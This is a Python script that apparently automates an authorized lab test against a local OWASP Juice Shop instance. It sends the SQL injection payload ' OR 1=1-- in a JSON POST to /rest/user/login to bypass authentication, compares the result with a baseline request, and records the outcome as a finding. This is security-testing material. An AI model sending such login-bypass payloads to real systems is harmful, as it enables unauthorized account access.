"""Cairn: a single real, scripted worker turn against OWASP Juice Shop (real, running instance).

Adapted from security-scan/cairn-lab/run_real_scan.py (which targets this repo's own
sqli-lab/vulnerable_app.py GET-query login). Juice Shop's actual login is a JSON POST to
/rest/user/login, so the exploit/baseline commands are rewritten for that shape. Everything
else (CairnClient direct-drive pattern, no dispatcher/Docker/LLM) is identical and follows the
same authorized-lab reasoning in cairn-authorized-lab-runbook.md Section 7: Juice Shop is a
self-owned, locally-run demo app, the same scope tier already used for the Strix run this
session.

Usage:
    python3 run_real_scan_juiceshop.py --cairn-src /path/to/Cairn/cairn/src \
        --base-url http://127.0.0.1:8010 --target http://127.0.0.1:3000
"""
import argparse
import subprocess
import sys


def run(cairn_src: str, base_url: str, target: str) -> str:
    sys.path.insert(0, cairn_src)
    from cairn.dispatcher.protocol.client import CairnClient

    client = CairnClient(base_url)

    res = client._request_json(
        "POST",
        "/projects",
        json={
            "title": "juiceshop-cairn-run",
            "origin": target,
            "goal": "find and report SQL injection auth bypass in /rest/user/login",
            "bootstrap_enabled": False,
        },
    )
    if not res.ok:
        raise RuntimeError("project creation failed: %s" % res.text)
    project_id = res.data["project"]["id"]

    create = client.create_intent(
        project_id, from_ids=["origin"],
        description="investigate /rest/user/login for SQL injection", creator="worker-1",
    )
    if not create.ok:
        raise RuntimeError("create_intent failed: %s" % create.text)
    intent_id = create.data["id"]

    hb = client.heartbeat(project_id, intent_id, "worker-1")
    if not hb.ok:
        raise RuntimeError("heartbeat failed: %s" % hb.text)

    exploit_cmd = [
        "curl", "-s", "-X", "POST", target + "/rest/user/login",
        "-H", "Content-Type: application/json",
        "-d", '{"email":"\' OR 1=1--","password":"x"}',
    ]
    baseline_cmd = [
        "curl", "-s", "-X", "POST", target + "/rest/user/login",
        "-H", "Content-Type: application/json",
        "-d", '{"email":"nope@nope.com","password":"nope"}',
    ]
    exploit_out = subprocess.run(exploit_cmd, capture_output=True, timeout=10).stdout.decode("utf-8", "replace")
    baseline_out = subprocess.run(baseline_cmd, capture_output=True, timeout=10).stdout.decode("utf-8", "replace")

    finding_desc = (
        "SQL Injection Authentication Bypass in /rest/user/login (OWASP Juice Shop). "
        "Request: POST /rest/user/login {\"email\":\"' OR 1=1--\",\"password\":\"x\"} -> "
        + exploit_out.strip().replace("\n", " | ")
        + ". Baseline (invalid creds): POST /rest/user/login {\"email\":\"nope@nope.com\"} -> "
        + baseline_out.strip().replace("\n", " | ")
        + ". Prior hand-confirmed in security-scan/sqli-lab-coverage.ja.md (2026-11-27)."
    )

    conclude = client.conclude(project_id, intent_id, "worker-1", finding_desc)
    if not conclude.ok:
        raise RuntimeError("conclude failed: %s" % conclude.text)

    return client.export_project(project_id)


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--cairn-src", required=True)
    ap.add_argument("--base-url", default="http://127.0.0.1:8010")
    ap.add_argument("--target", default="http://127.0.0.1:3000")
    a = ap.parse_args()
    print(run(a.cairn_src, a.base_url, a.target))
